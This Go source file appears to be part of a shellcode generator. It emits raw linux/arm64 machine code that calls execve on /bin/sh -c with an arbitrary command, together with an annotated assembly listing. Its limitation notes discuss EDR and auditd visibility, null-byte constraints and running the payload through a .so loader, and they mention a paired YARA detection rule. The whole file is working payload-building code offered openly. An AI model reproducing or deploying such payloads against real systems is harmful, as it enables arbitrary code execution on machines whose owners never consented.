package scgen

import (
	"fmt"
	"strings"
)

// linux/arm64 syscall numbers. The kernel ABI puts the number in x8 and traps
// with SVC #0 — both different from Darwin, which uses x16 and SVC #0x80. The
// numbers differ too, so a payload ported between the two by changing only the
// constant would trap into the wrong call.
const (
	linuxARM64SysExit   = 93
	linuxARM64SysExecve = 221
)

// linuxARM64Exec builds execve("/bin/sh", {"/bin/sh", "-c", cmd, NULL}, NULL)
// for linux/arm64.
//
// The structure is identical to the Darwin stub — stack-built argv, every
// pointer from ADR — which is the point: the instruction sequence is the same
// ISA, and only the ABI differs. Sharing the layout keeps the two honest about
// each other, and the two differences are exactly the three lines below.
func linuxARM64Exec(cmd string) (Result, error) {
	if cmd == "" {
		return Result{}, fmt.Errorf("scgen: linux/arm64 exec needs a command")
	}
	if strings.ContainsRune(cmd, 0) {
		return Result{}, fmt.Errorf("scgen: the command contains a NUL byte; it is embedded as a " +
			"C string, so the payload would silently truncate at that point")
	}

	const (
		rPath  = 0
		rArgv  = 1
		rEnvp  = 2
		rDashC = 3
		rCmd   = 4
		rSys   = 8 // x8 on Linux, not x16
	)

	path := []byte("/bin/sh\x00")
	dashC := []byte("-c\x00")
	cmdB := append([]byte(cmd), 0)

	const nIns = 13
	codeLen := nIns * 4
	offPath := codeLen
	offDashC := offPath + len(path)
	offCmd := offDashC + len(dashC)

	var code []byte
	code = emit(code,
		adr(rPath, int32(offPath-0)),
		adr(rDashC, int32(offDashC-4)),
		adr(rCmd, int32(offCmd-8)),
		subSPImm(32),
		stpSP(rPath, rDashC, 0),
		stpSP(rCmd, regXZR, 16),
		movFromSP(rArgv),
		movzImm(rEnvp, 0),
		movzImm(rSys, linuxARM64SysExecve),
		svcImm(0), // SVC #0, not #0x80
		movzImm(rPath, 1),
		movzImm(rSys, linuxARM64SysExit),
		svcImm(0),
	)
	if len(code) != codeLen {
		return Result{}, fmt.Errorf("scgen: emitted %d bytes of code but the string offsets were "+
			"computed for %d", len(code), codeLen)
	}
	code = append(code, path...)
	code = append(code, dashC...)
	code = append(code, cmdB...)

	listing := []string{
		fmt.Sprintf("adr  x0, +%d            ; x0 = \"/bin/sh\"", offPath),
		fmt.Sprintf("adr  x3, +%d            ; x3 = \"-c\"", offDashC),
		fmt.Sprintf("adr  x4, +%d            ; x4 = the command", offCmd),
		"sub  sp, sp, #32        ; room for a 4-entry argv",
		"stp  x0, x3, [sp]       ; argv[0] = path, argv[1] = \"-c\"",
		"stp  x4, xzr, [sp,#16]  ; argv[2] = cmd,  argv[3] = NULL",
		"mov  x1, sp             ; x1 = argv",
		"mov  x2, #0             ; x2 = envp = NULL",
		fmt.Sprintf("mov  x8, #%d          ; __NR_execve", linuxARM64SysExecve),
		"svc  #0",
		"mov  x0, #1             ; only reached if execve failed",
		fmt.Sprintf("mov  x8, #%d           ; __NR_exit", linuxARM64SysExit),
		"svc  #0",
		fmt.Sprintf("+%d: \"/bin/sh\"", offPath),
		fmt.Sprintf("+%d: \"-c\"", offDashC),
		fmt.Sprintf("+%d: %q", offCmd, cmd),
	}

	return Result{
		Code:    code,
		Listing: listing,
		RestGaps: []string{
			"IT SPAWNS A SHELL. /bin/sh -c puts the whole command line in front of anything " +
				"watching execve — auditd, eBPF, any EDR. This is a payload for getting code " +
				"running, not for staying unnoticed.",
			"NO NULL-FREE FORM. The embedded strings are NUL-terminated and the MOVZ immediates " +
				"contain zero bytes. Bad bytes are reported with offsets; nothing is rewritten, " +
				"because avoiding a byte needs an encoder with a decoder stub and there is none.",
			"NO FORK. execve REPLACES the calling process, so a loader does not survive to clean " +
				"up or report back. In the .so container that means the program the user " +
				"launched never runs.",
			"arm64 ONLY. linux/amd64 needs an entirely different encoding (syscall number in " +
				"rax, the SYSCALL instruction, different numbers). It is not generated here and " +
				"not quietly substituted.",
			"NO ANTI-ANALYSIS. \"/bin/sh\" sits in the bytes as plain ASCII, which is what the " +
				"paired YARA rule anchors on.",
		},
	}, nil
}
